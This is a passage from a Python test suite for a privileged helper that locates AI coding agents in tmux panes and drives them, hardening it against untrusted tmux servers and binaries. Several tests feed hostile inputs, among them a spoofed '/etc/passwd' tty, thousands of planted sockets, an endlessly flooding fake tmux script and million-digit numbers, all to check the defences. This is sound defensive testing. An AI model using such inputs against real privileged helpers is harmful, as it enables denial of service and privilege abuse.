            raise subprocess.TimeoutExpired(argv, 1)
        for system, patched in on_each_system(FakeTable(table, facts)):
            with self.subTest(system=system):
                self.assertTrue(pressed(system, patched))
                for spoil in (
                        # tmux, or either ps, does not answer or fails.
                        lambda argv, answer: fails(argv, answer) if argv[0] == "tmux" else answer,
                        lambda argv, answer: fails(argv, answer) if "-t" in argv and argv[0] == "ps" else answer,
                        lambda argv, answer: completed(argv, 1, "x") if argv[0] == "ps" else answer,
                        # The pane has no terminal, or names something else.
                        lambda argv, answer: completed(argv, 0, "%3 610\n") if argv[0] == "tmux" else answer,
                        lambda argv, answer: completed(argv, 0, "%3 610 /etc/passwd 1 0\n")
                        if argv[0] == "tmux" else answer,
                        lambda argv, answer: completed(argv, 0, "%3 610 /dev/pts/2 1 0\n%3 611 /dev/pts/3 1 0\n")
                        if argv[0] == "tmux" else answer,
                        lambda argv, answer: completed(argv, 0, "%3 610 /dev/pts/2 1\n")
                        if argv[0] == "tmux" else answer):
                    self.assertFalse(pressed(system, patched, spoil))
                # The words those leave out or spoil are all it takes.
                self.assertTrue(pressed(system, patched, lambda argv, answer: completed(
                    argv, 0, "%3 610 /dev/pts/2 1 0\n") if argv[0] == "tmux" else answer))
        with on_darwin():
            self.assertFalse(pressed("Darwin", Together(), lambda argv, answer: fails(argv, answer)
                                     if argv[0] == "lsof" else answer))
        table_of = FakeTable(table, facts)
        with on_linux(table_of), mock.patch.object(helper, "proc_link", side_effect=OSError(13, "denied")):
            self.assertFalse(pressed("Linux", Together()))
        with mock.patch.object(helper, "MAX_ON_TERMINAL", 2):
            for system, patched in on_each_system(table_of):
                self.assertFalse(pressed(system, patched), system)
        # Not every descriptor read, or not in time, is not knowing: the one
        # that reads the keyboard may be among the rest.
        with on_linux(table_of):
            for limit, expected in ((2, False), (3, True)):
                with mock.patch.object(helper, "MAX_FDS_PER_PROCESS", limit):
                    self.assertIs(pressed("Linux", Together()), expected)
            clock = [1000.0]

            def slow(pid, name, limit):
                clock[0] += helper.TERMINAL_SECONDS
                return table_of.proc_names(pid, name, limit)
            with mock.patch.object(helper, "proc_names", slow), \
                    mock.patch.object(helper.time, "monotonic", lambda: clock[0]):
                self.assertFalse(pressed("Linux", Together()))
            self.assertLessEqual(clock[0], 1000 + 2 * helper.TERMINAL_SECONDS)


# A pane's own processes, for real: a session that has a terminal, a shell's
# part in it (which group is in front), and agents that are really a shell
# asleep. Not sleep itself: where coreutils is one program, that goes by the
# name it is started under. One that is "piped" is a shell too, does what it
# is then told through its input, and prints to the terminal.
A_REAL_PANE = r"""
import fcntl, json, os, signal, subprocess, sys, termios, time
terminal = os.open(sys.argv[1], os.O_RDWR)
fcntl.ioctl(terminal, termios.TIOCSCTTY, 0)
signal.signal(signal.SIGTTOU, signal.SIG_IGN)
def run(name, group, stdin):
    return subprocess.Popen([name, "-c", "sleep 60; :"], executable="/bin/sh", stdin=stdin,
                            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                            preexec_fn=lambda: os.setpgid(0, group)).pid
children, pipes = {}, {}
for line in sys.stdin:
    order = json.loads(line)
    if order[0] == "run":
        _, name, group, piped = order
        children[name] = run(name, children.get(group, 0), subprocess.PIPE if piped else terminal)
    elif order[0] == "piped":
        _, name, group, words = order
        child = subprocess.Popen([name, "-s"] + words, executable="/bin/sh", stdin=subprocess.PIPE,
                                 stdout=terminal, stderr=terminal,
                                 preexec_fn=lambda: os.setpgid(0, children.get(group, 0)))
        children[name], pipes[name] = child.pid, child.stdin
    elif order[0] == "say":
        pipes[order[1]].write(order[2].encode() + b"\n")
        pipes[order[1]].flush()
    elif order[0] == "front":
        os.tcsetpgrp(terminal, os.getpgid(children[order[1]]) if order[1] else os.getpgrp())
    elif order[0] == "stop":
        os.kill(children[order[1]], signal.SIGSTOP)
        os.waitpid(children[order[1]], os.WUNTRACED)
    print(json.dumps(dict(children, shell=os.getpid())), flush=True)
for pid in children.values():
    try:
        os.killpg(os.getpgid(pid), signal.SIGKILL)
    except OSError:
        pass
"""


class RealPaneTests(unittest.TestCase):
    """The press-time check against real processes on a real terminal, as
    this system's own ps, and lsof or /proc, describe them."""

    def setUp(self):
        import pty
        master, slave = pty.openpty()
        self.addCleanup(os.close, master)
        self.terminal = os.ttyname(slave)
        self.shell = subprocess.Popen(
            [sys.executable, "-I", "-B", "-W", "ignore", "-c", A_REAL_PANE, self.terminal],
            stdin=subprocess.PIPE, stdout=subprocess.PIPE, start_new_session=True)
        os.close(slave)
        self.addCleanup(self.end)
        self.pids = {}

    def end(self):
        self.shell.stdin.close()
        self.shell.wait(20)
        self.shell.stdout.close()

    def tell(self, *order):
        self.shell.stdin.write((json.dumps(order) + "\n").encode())
        self.shell.stdin.flush()
        self.pids = json.loads(self.shell.stdout.readline().decode())

    def takes_keys(self, name):
        pane = {"socket": "/tmp/tmux-x/default", "id": "%3", "uid": os.geteuid()}
        entry = {"socket": pane["socket"], "id": "%3", "tty": self.terminal, "typed": "1", "mode": "0"}
        with mock.patch.object(helper, "tmux_panes",
                               return_value={(self.pids["shell"], os.geteuid()): entry}):
            return helper.target_still_there(self.pids[name], name, pane)

    def test_only_the_one_agent_in_front_takes_keys(self):
        self.tell("run", "codex", None, False)
        self.tell("front", "codex")
        self.assertTrue(self.takes_keys("codex"))
        # Not under another name, in the background, or stopped.
        self.pids["claude"] = self.pids["codex"]
        self.assertFalse(self.takes_keys("claude"))
        self.tell("front", None)
        self.assertFalse(self.takes_keys("codex"))
        self.tell("front", "codex")
        self.assertTrue(self.takes_keys("codex"))
        # Suspended, with another started after it.
        self.tell("stop", "codex")
        self.assertFalse(self.takes_keys("codex"))
        self.tell("run", "claude", None, False)
        self.tell("front", "claude")
        for name in ("codex", "claude"):
            self.assertFalse(self.takes_keys(name), name)

    def test_two_agents_in_one_group_neither_takes_keys(self):
        self.tell("run", "claude", None, False)
        self.tell("front", "claude")
        self.tell("run", "codex", "claude", False)
        for name in ("codex", "claude"):
            self.assertFalse(self.takes_keys(name), name)

    def told(self, name, words):
        """Has a piped one do this, and waits until it has."""
        directory = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, directory, True)
        done = os.path.join(directory, "done")
        self.tell("say", name, "%s; : > '%s'" % (words, done))
        self.assertTrue(wait_until(lambda: os.path.exists(done), 20), words)

    def test_what_a_server_holds_open_is_seen(self):
        # In the group of the agent it belongs to, as most of them are.
        self.tell("run", "codex", None, False)
        self.tell("front", "codex")
        self.tell("piped", "claude", "codex", ["mcp", "serve"])
        for words, expected in ((":", True), ("exec 4<>%s" % self.terminal, True), ("exec 4</dev/tty", False),
                                ("exec 4<>/dev/tty", False), ("exec 4>/dev/tty", True),
                                ("exec 4<%s" % self.terminal, False), ("exec 4<&-", True),
                                ("exec 4<>%s >/dev/null 2>&1" % self.terminal, False)):
            self.told("claude", words)
            self.assertIs(self.takes_keys("codex"), expected, words)

    def test_an_agent_with_its_input_piped_in_takes_keys_while_it_reads_them(self):
        self.tell("piped", "codex", None, [])
        self.tell("front", "codex")
        for words, expected in ((":", False), ("exec 4</dev/tty", True), ("exec 4<&-", False),
                                ("exec 4<>%s" % self.terminal, False), ("exec 4<>/dev/tty", True)):
            self.told("codex", words)
            self.assertIs(self.takes_keys("codex"), expected, words)

    def test_an_agent_that_does_not_read_the_terminal_takes_no_keys(self):
        self.tell("run", "codex", None, True)
        self.tell("front", "codex")
        self.assertFalse(self.takes_keys("codex"))


class TmuxProgramTests(unittest.TestCase):
    """Which tmux a root helper runs. Its PATH is pinned to directories only
    root can change, which leaves Homebrew's tmux out on a macOS host, so
    tmux is found in a fixed list and vetted against the uid the client
    runs as: never one that anybody but root or that uid could replace."""

    def setUp(self):
        self.root = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, self.root, True)
        self.me = os.geteuid()
        self.bin = os.path.join(self.root, "bin")
        os.makedirs(self.bin)
        os.chmod(self.root, 0o755)
        os.chmod(self.bin, 0o755)
        self.tmux = os.path.join(self.bin, "tmux")
        with open(self.tmux, "w") as handle:
            handle.write("#!/bin/sh\n")
        os.chmod(self.tmux, 0o755)

    def as_root(self, uid, directories):
        with mock.patch.object(helper.os, "geteuid", return_value=0):
            return helper.tmux_program(uid, directories)

    def require_trusted_temp(self):
        # Every directory above the temp dir must be root's or ours and
        # writable by nobody else, as on macOS. Linux's /tmp is not.
        if not helper.path_trusted_for(self.root, self.me):
            self.skipTest("the temp dir sits under a directory others can write")

    def test_a_login_user_helper_keeps_its_own_path(self):
        if self.me == 0:
            self.skipTest("runs as root")
        self.assertEqual(helper.tmux_program(self.me, [self.bin]), "tmux")

    def test_root_runs_a_users_tmux_only_as_that_user(self):
        self.require_trusted_temp()
        if self.me == 0:
            self.skipTest("runs as root")
        self.assertEqual(self.as_root(self.me, [self.bin]), os.path.realpath(self.tmux))
        # Not as root, and not as a third account.
        self.assertIsNone(self.as_root(0, [self.bin]))
        self.assertIsNone(self.as_root(self.me + 1, [self.bin]))

    def test_a_directory_others_can_write_is_never_trusted(self):
        self.require_trusted_temp()
        os.chmod(self.bin, 0o777)
        self.assertIsNone(self.as_root(self.me, [self.bin]))
        os.chmod(self.bin, 0o755)
        os.chmod(self.tmux, 0o757)
        self.assertIsNone(self.as_root(self.me, [self.bin]))

    def test_a_link_is_vetted_where_it_leads(self):
        self.require_trusted_temp()
        loose = os.path.join(self.root, "loose")
        os.makedirs(loose)
        os.chmod(loose, 0o777)
        target = os.path.join(loose, "tmux")
        with open(target, "w") as handle:
            handle.write("#!/bin/sh\n")
        os.chmod(target, 0o755)
        links = os.path.join(self.root, "links")
        os.makedirs(links)
        os.chmod(links, 0o755)
        os.symlink(target, os.path.join(links, "tmux"))
        self.assertIsNone(self.as_root(self.me, [links]))
        # A link to a vetted file runs that file, by its real path.
        os.remove(os.path.join(links, "tmux"))
        os.symlink(self.tmux, os.path.join(links, "tmux"))
        self.assertEqual(self.as_root(self.me, [links]), os.path.realpath(self.tmux))

    def test_a_link_counts_only_where_it_sits(self):
        # Whoever can change a link chooses what runs, even when every file
        # it could lead to is root's own. A link in a directory this uid
        # owns may name a root-only program for this uid's clients, never
        # for root's or a third account's.
        self.require_trusted_temp()
        target = "/usr/bin/true"
        if not helper.root_only_path(target):
            self.skipTest("no root-only program to point at")
        links = os.path.join(self.root, "links")
        os.makedirs(links)
        os.chmod(links, 0o755)
        os.symlink(target, os.path.join(links, "tmux"))
        self.assertIsNone(self.as_root(0, [links]))
        self.assertIsNone(self.as_root(self.me + 1, [links]))
        if self.me != 0:
            self.assertEqual(self.as_root(self.me, [links]), target)

    def test_every_link_on_the_way_is_vetted(self):
        # links/tmux -> ../loose/hop -> bin/tmux: the hop sits in a
        # directory anybody can write, so anybody could repoint it.
        self.require_trusted_temp()
        loose = os.path.join(self.root, "loose")
        os.makedirs(loose)
        os.chmod(loose, 0o777)
        os.symlink(self.tmux, os.path.join(loose, "hop"))
        links = os.path.join(self.root, "links")
        os.makedirs(links)
        os.chmod(links, 0o755)
        os.symlink("../loose/hop", os.path.join(links, "tmux"))
        self.assertIsNone(self.as_root(self.me, [links]))
        # A relative link, as Homebrew makes, still resolves for its owner.
        os.remove(os.path.join(links, "tmux"))
        os.symlink("../bin/tmux", os.path.join(links, "tmux"))
        if self.me != 0:
            self.assertEqual(self.as_root(self.me, [links]), os.path.realpath(self.tmux))

    def test_a_root_server_client_gets_a_fixed_cwd_and_reduced_env(self):
        # The caller's working directory and environment reach root through
        # sudo, and a tmux client is a program root runs.
        seen = {}

        def run(argv, timeout=5, input=None, **options):
            seen.update(options)
            return completed(argv, 0, "")
        with mock.patch.object(helper.os, "geteuid", return_value=0), \
                mock.patch.dict(os.environ, {"HOME": "/caller", "TMUX": "x"}), \
                mock.patch.object(helper, "tmux_program", lambda uid: "/usr/bin/tmux"), \
                mock.patch.object(helper, "run_command", run):
            helper.tmux_command("/tmp/tmux-0/default", 0, ["list-panes"])
        self.assertEqual(seen.get("cwd"), "/")
        self.assertIn("env", seen)
        self.assertTrue(set(seen["env"]) <= set(helper.TMUX_CLIENT_ENV), seen["env"])

    def test_not_executable_or_missing_is_skipped(self):
        self.require_trusted_temp()
        os.chmod(self.tmux, 0o644)
        self.assertIsNone(self.as_root(self.me, [self.bin, os.path.join(self.root, "none")]))

    def test_root_runs_the_resolved_path_and_skips_a_server_without_one(self):
        calls = []

        def run(argv, timeout=5, input=None, **options):
            calls.append(list(argv))
            return completed(argv, 0, "")
        entry = mock.Mock(pw_name="alice", pw_gid=1500)
        with mock.patch.object(helper.os, "geteuid", return_value=0), \
                mock.patch("pwd.getpwuid", return_value=entry), \
                mock.patch.object(helper, "supplementary_groups", return_value=[1500]), \
                mock.patch.object(helper, "run_command", run):
            with mock.patch.object(helper, "tmux_program", lambda uid: "/opt/x/bin/tmux"):
                helper.tmux_command("/tmp/tmux-1500/default", 1500, ["list-panes"])
            with mock.patch.object(helper, "tmux_program", lambda uid: None):
                self.assertIsNone(helper.tmux_command("/tmp/tmux-1500/default", 1500,
                                                      ["list-panes"]))
        self.assertEqual(calls, [["/opt/x/bin/tmux", "-S", "/tmp/tmux-1500/default",
                                  "list-panes"]])

    def test_the_root_path_is_not_consulted(self):
        # A tmux the caller's PATH would find is never what root runs.
        self.require_trusted_temp()
        with mock.patch.dict(os.environ, {"PATH": self.bin}):
            self.assertIsNone(self.as_root(0, []))


class TmuxOwnerTests(unittest.TestCase):
    """A tmux client obeys its server, which can make it run a program or
    open a file, so the helper never connects as anyone but the server's
    owner."""

    def setUp(self):
        import socket as socket_module
        self.root = os.path.realpath(tempfile.mkdtemp(dir="/tmp"))
        self.addCleanup(shutil.rmtree, self.root, True)
        self.dir = os.path.join(self.root, "tmux-1")
        os.makedirs(self.dir)
        self.sock = os.path.join(self.dir, "default")
        self.server = socket_module.socket(socket_module.AF_UNIX)
        self.addCleanup(self.server.close)
        self.server.bind(self.sock)
        patcher = mock.patch.dict(os.environ, {"TMUX_TMPDIR": self.root})
        patcher.start()
        self.addCleanup(patcher.stop)
        self.me = os.geteuid()

    def ours(self):
        return [entry for entry in helper.tmux_sockets() if entry[0].startswith(self.root + "/")]

    def test_sockets_carry_their_owner(self):
        self.assertEqual(self.ours(), [(self.sock, self.me)])

    def test_known_users_are_looked_up_not_listed(self):
        # find_01JW8Kw8gKu8tbsTnhqtsEgM: anyone can fill /tmp, and their
        # own tmux-* directory, with names, and both were listed and sorted
        # in full on every snapshot. A user's directory is found by its
        # name, and only a share of it is read, its default first.
        mine = os.path.join(self.root, "tmux-%d" % self.me)
        os.makedirs(mine)
        default = os.path.join(mine, "default")
        import socket as socket_module
        server = socket_module.socket(socket_module.AF_UNIX)
        self.addCleanup(server.close)
        server.bind(default)
        for n in range(40):
            open(os.path.join(mine, "junk%02d" % n), "w").close()
            open(os.path.join(self.root, "noise%02d" % n), "w").close()
        listed = []
        real = os.scandir

        def scanning(path):
            listed.append(path)
            return real(path)
        skipped = []
        with mock.patch.object(helper.os, "scandir", scanning), \
                mock.patch.object(helper.os, "listdir", side_effect=AssertionError("listed")), \
                mock.patch.object(helper, "TMUX_DIRECTORY_ENTRIES", 4):
            found = helper.tmux_sockets(uids={self.me}, skipped=skipped)
        self.assertIn((default, self.me), found)
        self.assertNotIn(self.root, listed)
        self.assertNotIn("/tmp", listed)
        self.assertIn(mine, skipped)
        # Another uid's directory is not this one's to speak for.
        self.assertEqual(helper.tmux_sockets(uids={self.me + 1}), [])

    def test_plain_files_and_links_are_not_sockets(self):
        open(os.path.join(self.dir, "plain"), "w").close()
        os.symlink(self.sock, os.path.join(self.dir, "alias"))
        os.symlink(self.dir, os.path.join(self.root, "tmux-2"))
        self.assertEqual(self.ours(), [(self.sock, self.me)])

    def test_socket_owned_by_someone_else_than_its_directory_is_left_out(self):
        real_lstat = os.lstat

        def fake(path, *args, **kwargs):
            info = real_lstat(path, *args, **kwargs)
            if path == self.sock:
                return os.stat_result((info.st_mode, info.st_ino, info.st_dev, info.st_nlink,
                                       info.st_uid + 1, info.st_gid, info.st_size, 0, 0, 0))
            return info
        with mock.patch.object(helper.os, "lstat", fake):
            self.assertEqual(self.ours(), [])

    def test_identity(self):
        entry = mock.Mock(pw_name="alice", pw_gid=1500)
        self.assertEqual(helper.tmux_identity(self.me), {})
        if self.me != 0:
            self.assertIsNone(helper.tmux_identity(self.me + 1))
        with mock.patch.object(helper.os, "geteuid", return_value=0), \
                mock.patch("pwd.getpwuid", return_value=entry), \
                mock.patch.object(helper, "supplementary_groups", return_value=[1500, 27]):
            self.assertEqual(helper.tmux_identity(0), {})
            self.assertEqual(helper.tmux_identity(1501),
                             {"user": 1501, "group": 1500, "extra_groups": [1500, 27], "cwd": "/"})
        with mock.patch.object(helper.os, "geteuid", return_value=0), \
                mock.patch("pwd.getpwuid", side_effect=KeyError("no such uid")):
            # No account to take groups from: not contacted at all.
            self.assertIsNone(helper.tmux_identity(1501))

    def short_ints_only(self):
        # Turning digits into an int is quadratic on a python without the
        # digit limit (the stock macOS 3.9), so text a server or a screen
        # chose must never reach int() longer than a pid can be.
        real = int

        def bounded(value=0, *args):
            if isinstance(value, (str, bytes)) and len(value) > 20:
                raise AssertionError("int() of %d characters" % len(value))
            return real(value, *args)
        return mock.patch.object(helper, "int", bounded, create=True)

    def test_a_huge_pane_pid_is_skipped_unconverted(self):
        huge = "9" * 1000000
        run, _ = self.recorder({"/tmp/tmux-1500/default": "%1 " + huge + "\n%2 42\n",
                                "/tmp/tmux-1600/default": "%3 77\n"})
        entry = mock.Mock(pw_name="alice", pw_gid=1500)
        with mock.patch.object(helper, "tmux_sockets",
                               return_value=[("/tmp/tmux-1500/default", 1500),
                                             ("/tmp/tmux-1600/default", 1600)]), \
                mock.patch.object(helper.os, "geteuid", return_value=0), \
                mock.patch("pwd.getpwuid", return_value=entry), \
                mock.patch.object(helper, "supplementary_groups", return_value=[1500]), \
                mock.patch.object(helper, "tmux_program", lambda uid: "tmux"), \
                mock.patch.object(helper, "run_command", run), self.short_ints_only():
            panes = helper.tmux_panes()
        # The other line of that server, and the other user's server, still count.
        self.assertEqual(panes, {(42, 1500): {"socket": "/tmp/tmux-1500/default", "id": "%2"},
                                 (77, 1600): {"socket": "/tmp/tmux-1600/default", "id": "%3"}})

    def test_a_huge_option_number_on_screen_is_not_converted(self):
        screen = "❯ " + "0" * 1000000 + "1. Yes\n"
        with self.short_ints_only():
            self.assertFalse(helper.shows_selector(screen))
            self.assertTrue(helper.shows_selector("❯ 1. Yes\n"))

    def recorder(self, panes=None):
        calls = []

        def run(argv, timeout=5, input=None, **options):
            calls.append((list(argv), options))
            if "list-panes" in argv:
                return completed(argv, 0, (panes or {}).get(argv[2], ""))
            if "capture-pane" in argv:
                return completed(argv, 0, ("80 0\n" if "display-message" in argv else "") + "screen")
            return completed(argv, 0, "")
        return run, calls

    def test_root_lists_another_users_panes_as_that_user(self):
        entry = mock.Mock(pw_name="alice", pw_gid=1500)
        run, calls = self.recorder({"/tmp/tmux-1500/default": "%1 42\n"})
        with mock.patch.object(helper, "tmux_sockets",
                               return_value=[("/tmp/tmux-1500/default", 1500),
                                             ("/tmp/tmux-0/default", 0)]), \
                mock.patch.object(helper.os, "geteuid", return_value=0), \
                mock.patch("pwd.getpwuid", return_value=entry), \
                mock.patch.object(helper, "supplementary_groups", return_value=[1500]), \
                mock.patch.object(helper, "tmux_program", lambda uid: "tmux"), \
                mock.patch.object(helper, "run_command", run):
            panes = helper.tmux_panes()
        self.assertEqual(panes, {(42, 1500): {"socket": "/tmp/tmux-1500/default", "id": "%1"}})
        by_socket = dict((argv[2], options) for argv, options in calls)
        for options in by_socket.values():
            self.assertIn("env", options)
            del options["env"]
            self.assertEqual(options.pop("output_limit"), helper.TMUX_OUTPUT_MAX)
            # In a session of its own, for root's own server too.
            self.assertIs(options.pop("start_new_session"), True)
            self.assertIs(options.pop("sweep"), False)
        self.assertEqual(by_socket["/tmp/tmux-1500/default"],
                         {"user": 1500, "group": 1500, "extra_groups": [1500], "cwd": "/"})
        # Root's own server is root's: run as root, as before, but from /
        # and with none of the caller's environment.
        self.assertEqual(by_socket["/tmp/tmux-0/default"], {"cwd": "/"})

    def test_login_user_never_contacts_another_users_server(self):
        if self.me == 0:
            self.skipTest("runs as root")
        run, calls = self.recorder()
        with mock.patch.object(helper, "tmux_sockets",
                               return_value=[("/tmp/tmux-x/default", self.me + 1)]), \
                mock.patch.object(helper, "run_command", run):
            self.assertEqual(helper.tmux_panes(), {})
        self.assertEqual(calls, [])

    def test_drive_requests_run_as_the_sockets_owner(self):
        entry = mock.Mock(pw_name="alice", pw_gid=1500)
        run, calls = self.recorder()
        pane = {"socket": self.sock, "id": "%3"}
        with mock.patch.object(helper.os, "geteuid", return_value=0), \
                mock.patch("pwd.getpwuid", return_value=entry), \
                mock.patch.object(helper, "supplementary_groups", return_value=[1500]), \
                mock.patch.object(helper, "tmux_program", lambda uid: "tmux"), \
                mock.patch.object(helper, "run_command", run), \
                mock.patch.object(helper.time, "sleep"):
            self.assertEqual(helper.handle_tmux({"cmd": "capture", "pane": pane}),
                             {"text": "screen", "columns": 80, "in_mode": False})
            self.assertEqual(helper.handle_tmux({"cmd": "keys", "pane": pane, "keys": ["1"],
                                                 "expect": []}), {"sent": True})
            self.assertEqual(helper.handle_tmux({"cmd": "paste", "pane": pane, "text": "x"}),
                             {"sent": True})
        self.assertTrue(calls)
        for argv, options in calls:
            self.assertEqual(options.get("user"), self.me, argv)
            self.assertEqual(options.get("group"), 1500, argv)

    def test_login_user_refuses_a_pane_on_another_users_server(self):
        if self.me == 0:
            self.skipTest("runs as root")
        run, calls = self.recorder()
        pane = {"socket": self.sock, "id": "%3"}
        with mock.patch.object(helper, "valid_pane",
                               return_value={"socket": self.sock, "id": "%3", "uid": self.me + 1}), \
                mock.patch.object(helper, "run_command", run):
            for request in ({"cmd": "capture", "pane": pane},
                            {"cmd": "keys", "pane": pane, "keys": ["1"], "expect": []},
                            {"cmd": "paste", "pane": pane, "text": "x"}):
                self.assertEqual(helper.handle_tmux(request), {"ok": False, "error": "bad pane"})
        self.assertEqual(calls, [])


class TmuxBudgetTests(unittest.TestCase):
    """Any user can make sockets under /tmp/tmux-* that accept and never
    answer, or stream without end, so the tmux servers a snapshot or a
    press-time check contacts are bounded in number, time and output."""

    def setUp(self):
        self.now = [1000.0]
        self.real_monotonic = time.monotonic
        clock = mock.patch.object(helper.time, "monotonic", lambda: self.now[0])
        clock.start()
        self.addCleanup(clock.stop)
        identity = mock.patch.object(helper, "tmux_identity", return_value={})
        identity.start()
        self.addCleanup(identity.stop)
        self.calls = []

    def runner(self, silent):
        """A run_command whose servers owned by `silent` take their whole
        timeout to say nothing, and whose others answer at once."""
        def run(argv, timeout=5, input=None, **options):
            self.calls.append((argv[2], timeout))
            self.assertIn("output_limit", options)
            if argv[2].startswith("/tmp/tmux-%d/" % silent):
                self.now[0] += timeout
                raise subprocess.TimeoutExpired(argv, timeout)
            return completed(argv, 0, "%%7 %s\n" % argv[2].rsplit("-", 1)[-1].split("/")[0])
        return run

    def sockets(self, uids=None, skipped=None):
        planted = [("/tmp/tmux-1000/s%04d" % i, 1000) for i in range(3000)]
        return planted + [("/tmp/tmux-1001/default", 1001), ("/tmp/tmux-1002/default", 1002)]

    def test_silent_sockets_of_one_user_cannot_hide_anothers_panes(self):
        skipped = []
        with mock.patch.object(helper, "tmux_sockets", self.sockets), \
                mock.patch.object(helper, "run_command", self.runner(silent=1000)):
            panes = helper.tmux_panes(uids={1000, 1001}, skipped=skipped)
        self.assertIn((1001, 1001), panes)
        # Only servers of users with an agent are contacted at all.
        self.assertNotIn("/tmp/tmux-1002/default", [socket for socket, _ in self.calls])
        tried = len([c for c in self.calls if "tmux-1000" in c[0]])
        self.assertLessEqual(tried, helper.TMUX_SOCKETS_PER_USER)
        self.assertLessEqual(self.now[0] - 1000.0, helper.TMUX_PANES_BUDGET_SECONDS)
        self.assertTrue(all(timeout <= helper.TMUX_LIST_SECONDS for _, timeout in self.calls))
        # The rest are reported as not looked at.
        self.assertEqual(len(skipped), 3000 - tried)

    def test_each_user_is_capped_even_when_time_remains(self):
        sockets = [("/tmp/tmux-1000/s%04d" % i, 1000) for i in range(50)]
        skipped = []

        def run(argv, timeout=5, input=None, **options):
            self.calls.append((argv[2], timeout))
            return completed(argv, 0, "")
        with mock.patch.object(helper, "tmux_sockets", return_value=sockets), \
                mock.patch.object(helper, "run_command", run):
            helper.tmux_panes(skipped=skipped)
        self.assertEqual(len(self.calls), helper.TMUX_SOCKETS_PER_USER)
        self.assertEqual(len(skipped), 50 - helper.TMUX_SOCKETS_PER_USER)

    def test_the_time_budget_holds_across_users(self):
        sockets = [("/tmp/tmux-%d/default" % uid, uid) for uid in range(2000, 2100)]
        skipped = []

        def run(argv, timeout=5, input=None, **options):
            self.calls.append((argv[2], timeout))
            self.now[0] += timeout
            raise subprocess.TimeoutExpired(argv, timeout)
        with mock.patch.object(helper, "tmux_sockets", return_value=sockets), \
                mock.patch.object(helper, "run_command", run):
            self.assertEqual(helper.tmux_panes(skipped=skipped), {})
        self.assertLessEqual(self.now[0] - 1000.0, helper.TMUX_PANES_BUDGET_SECONDS)
        self.assertEqual(len(skipped) + len(self.calls), 100)
        self.assertTrue(skipped)

    def test_snapshot_warns_about_servers_not_contacted(self):
        ps = PS_SAMPLE
        runner = FakeRunner(ps=ps)
        with mock.patch.object(helper, "tmux_panes",
                               side_effect=lambda uids=None, only=None, skipped=None, **options:
                               skipped.extend(["/tmp/tmux-1000/x"]) or {}), \
                mock.patch.object(helper, "process_cwd", return_value="/work"), \
                mock.patch.object(helper, "real_uids", return_value={}), \
                mock.patch("pwd.getpwuid", side_effect=KeyError("no such uid")), \
                mock.patch.object(helper, "run_command", runner):
            warnings = []
            helper.agent_processes(warnings)
        self.assertTrue(any("not contacted" in warning for warning in warnings), warnings)

    def test_press_time_check_contacts_only_the_panes_own_server(self):
        sockets = [("/tmp/tmux-1000/default", 1000), ("/tmp/tmux-1000/other", 1000),
                   ("/tmp/tmux-1001/default", 1001)]
        table = FakeTable(PS_SAMPLE)
        contacted = []

        def run(argv, timeout=5, input=None, **options):
            if argv[0] in ("ps", "lsof"):
                return completed(argv, *reversed(getattr(table, argv[0])(argv)))
            contacted.append(argv[2])
            return completed(argv, 0, with_terminals("%3 610\n", table, argv))
        # The pane's own server is examined where it is; nothing is listed.
        with mock.patch.object(helper, "tmux_sockets", side_effect=AssertionError("listed")), \
                mock.patch.object(helper, "tmux_socket",
                                  side_effect=lambda path, uids: [s for s in sockets
                                                                  if s[0] == path and s[1] in uids]), \
                mock.patch.object(helper, "proc_bytes", table.proc_bytes), \
                mock.patch.object(helper, "proc_names", table.proc_names), \
                mock.patch.object(helper, "proc_link", table.proc_link), \
                mock.patch.object(helper, "run_command", run):
            self.assertTrue(helper.target_still_there(
                700, "claude", {"socket": "/tmp/tmux-1000/default", "id": "%3", "uid": 1000}))
        self.assertEqual(contacted, ["/tmp/tmux-1000/default"])

    def test_output_is_bounded(self):
        with mock.patch.object(helper.time, "monotonic", self.real_monotonic):
            with self.assertRaises(subprocess.SubprocessError):
                helper.run_command(["/bin/sh", "-c", "while :; do echo xxxxxxxxxxxxxxxx; done"],
                                   timeout=30, output_limit=64 * 1024)
            done = helper.run_command(["/bin/sh", "-c", "echo hello; echo there >&2"],
                                      timeout=5, output_limit=64 * 1024)
        self.assertEqual((done.returncode, done.stdout, done.stderr),
                         (0, b"hello\n", b"there\n"))

    def test_output_is_bounded_with_input_too(self):
        # load-buffer is fed the paste on stdin, and what comes back is
        # still the server's to choose.
        with mock.patch.object(helper.time, "monotonic", self.real_monotonic):
            began = self.real_monotonic()
            with self.assertRaises(helper.OutputTooLarge):
                helper.run_command(["/bin/sh", "-c", "cat >/dev/null; while :; do echo xxxxxxxx; done"],
                                   timeout=5, input=b"paste", output_limit=64 * 1024)
            self.assertLess(self.real_monotonic() - began, 10)
            # Every byte of a paste larger than a pipe holds still arrives.
            paste = b"y" * (1024 * 1024 + 7)
            done = helper.run_command(["/bin/sh", "-c", "wc -c"], timeout=10, input=paste,
                                      output_limit=64 * 1024)
            self.assertEqual(int(done.stdout.strip()), len(paste))
            done = helper.run_command(["/bin/sh", "-c", "cat"], timeout=5, input=b"",
                                      output_limit=1024)
            self.assertEqual(done.stdout, b"")

    def test_a_paste_load_carries_the_bound(self):
        root = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, root, True)
        flood = os.path.join(root, "tmux")
        with open(flood, "w") as handle:
            handle.write("#!/bin/sh\ncat >/dev/null\nwhile :; do echo xxxxxxxx; done\n")
        os.chmod(flood, 0o755)
        with mock.patch.object(helper.time, "monotonic", self.real_monotonic), \
                mock.patch.object(helper, "tmux_program", lambda uid: flood):
            self.assertIsNone(helper.tmux_command(
                "/tmp/tmux-%d/default" % os.geteuid(), os.geteuid(),
                ["load-buffer", "-b", "b", "-"], input=b"reply"))
        seen = {}

        def run(argv, timeout=5, input=None, **options):
            seen.update(options)
            return completed(argv, 0, "")
        with mock.patch.object(helper, "tmux_program", lambda uid: "tmux"), \
                mock.patch.object(helper, "run_command", run):
            helper.tmux_command("/tmp/tmux-%d/default" % os.geteuid(), os.geteuid(),
                                ["load-buffer", "-b", "b", "-"], input=b"reply")
        self.assertEqual(seen.get("output_limit"), helper.TMUX_OUTPUT_MAX)

    def test_bounded_output_still_times_out(self):
        with mock.patch.object(helper.time, "monotonic", self.real_monotonic):
            began = self.real_monotonic()
            with self.assertRaises(subprocess.TimeoutExpired):
                helper.run_command(["/bin/sh", "-c", "sleep 10"], timeout=0.5,
                                   output_limit=1024)
            self.assertLess(self.real_monotonic() - began, 5)


# How long a test waits for what is to come at once. On a machine with a few
